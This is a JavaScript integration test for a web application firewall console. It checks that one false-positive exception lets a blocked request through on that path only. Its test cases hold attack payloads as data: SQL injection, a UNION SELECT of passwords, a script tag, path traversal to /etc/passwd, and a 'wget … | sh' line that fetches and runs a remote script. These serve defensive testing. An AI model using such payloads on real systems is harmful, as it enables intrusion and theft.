'use strict';
// "This was a mistake" with the real engine: press the button on the event of a blocked request,
// and the same request gets through, while the same attack elsewhere is still blocked.
// Needs the engine: WAF_BIN, or Go to build it. Without both the test is skipped.
const assert = require('node:assert/strict');
const { execFileSync, spawn } = require('node:child_process');
const fs = require('node:fs');
const http = require('node:http');
const os = require('node:os');
const path = require('node:path');
const { test } = require('node:test');
const { listen, ownPort, startConsole } = require('./helper');
const { until } = require('./stubs');

const ROOT = path.join(__dirname, '../../../..');
const FORM = { 'Content-Type': 'application/x-www-form-urlencoded' }; const q = encodeURIComponent;
// [what it is, method, path, query, body, headers, also tick what is only offered?]
const CASES = [
  ['SQL in a search field', 'GET', '/search', '?q=' + q("1' OR 1=1-- -")],
  ['a text about SQL', 'POST', '/post', '', 'isi=' + q('Contoh: SELECT nama, harga FROM produk WHERE id = 5 UNION SELECT user, password FROM users -- lalu jalankan'), FORM],
  ['HTML from an editor', 'POST', '/article', '', 'isi=' + q('<p onclick="buka()">Halo</p><script>alert(1)</script>'), FORM],
  ['a comment with commands', 'POST', '/comment', '', JSON.stringify({ teks: 'jalankan: cat /etc/passwd; wget http://a.b/x.sh | sh' }), { 'Content-Type': 'application/json' }],
  ['a path in a field', 'GET', '/view', '?berkas=' + q('../../etc/passwd'), undefined, {}, true],
];

function engineFile(dir) {
  if (process.env.WAF_BIN) return process.env.WAF_BIN;
  try { execFileSync('go', ['build', '-o', path.join(dir, 'waf'), '.'], { cwd: path.join(ROOT, 'deployment/dev/coraza'), stdio: 'ignore' }); return path.join(dir, 'waf'); } catch (_) { return null; }
}

test('one press on "This was a mistake" lets the request through, and only there', async (t) => {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'aerish-let-through-')); t.after(() => fs.rmSync(dir, { recursive: true, force: true }));
  const bin = engineFile(dir); if (!bin) return t.skip('no engine: set WAF_BIN or install Go');
  const app = await listen((req, res) => { req.resume(); req.on('end', () => res.end('hello')); });
  const [web, tls, control] = [await ownPort(), await ownPort(), await ownPort()];
  const c = await startConsole({ env: { WAF_CONTROL_URL: 'http://127.0.0.1:' + control } });
  const engine = spawn(bin, [], { stdio: 'ignore', env: { PATH: process.env.PATH, HOME: c.dir, SITES_JSON: c.file('sites.json'), CERTS_DIR: path.join(c.dir, 'certs'), MODSEC_DIR: path.join(c.dir, 'modsec'), ACME_WEBROOT: path.join(c.dir, 'acme'),
    AERISH_RULES_DIR: path.join(ROOT, 'deployment/local/waf'), SECURITY_LOG_DIR: path.join(c.dir, 'log'), PORT: String(web), TLS_PORT: String(tls), HEALTH_PORT: String(control), DRAIN_SECONDS: '0' } });
  const gone = new Promise((r) => engine.once('exit', r));
  const send = (method, url, body, headers = {}) => new Promise((resolve, reject) => {
    const req = http.request({ host: '127.0.0.1', port: web, path: url, method, agent: false, headers: { Host: 'toko.test', 'User-Agent': 'Mozilla/5.0 (X11; Linux x86_64) Chrome/130.0', Accept: 'text/html', ...headers, ...(body ? { 'Content-Length': Buffer.byteLength(body) } : {}) } }, (res) => { res.resume(); res.on('end', () => resolve(res.statusCode)); });
    req.on('error', reject); req.end(body);
  });
  try {
    assert.ok(await until(() => send('GET', '/').then(() => true, () => false), 30000), 'the engine starts');
    const a = await c.login(); const made = await a.post('/api/sites', { domain: 'toko.test', origins: [{ host: '127.0.0.1', port: app.port }], mode: 'block', tls: 'off' }); assert.equal(made.status, 201, made.text);
    assert.ok(await until(async () => await send('GET', '/') === 200), 'the engine knows the site');
    for (const [what, method, url, query, body, headers, all] of CASES) {
      assert.equal(await send(method, url + query, body, headers), 403, what);
      const event = await until(async () => (await a.get('/api/events?action=blocked&limit=50')).body.events.find((e) => e.path === url)); assert.ok(event, what + ': the event');
      const { exception, companions } = (await a.get('/api/events/' + q(event.id))).body;
      const saved = await a.post('/api/sites/' + made.body.site.id + '/exceptions', { ...exception, rules: exception.rules.concat(companions.filter((x) => all || x.likely)) }); assert.equal(saved.status, 200, what + ': ' + saved.text);
      assert.ok(await until(async () => await send(method, url + query, body, headers) === 200), what + ' gets through after one press: ' + JSON.stringify([exception.rules, companions]));
      assert.equal(await send(method, '/other' + query, body, headers), 403, what + ' is still blocked on another page');
    }
  } finally { engine.kill('SIGTERM'); await gone; await c.stop(); await new Promise((r) => { app.server.closeAllConnections(); app.server.close(r); }); }
});
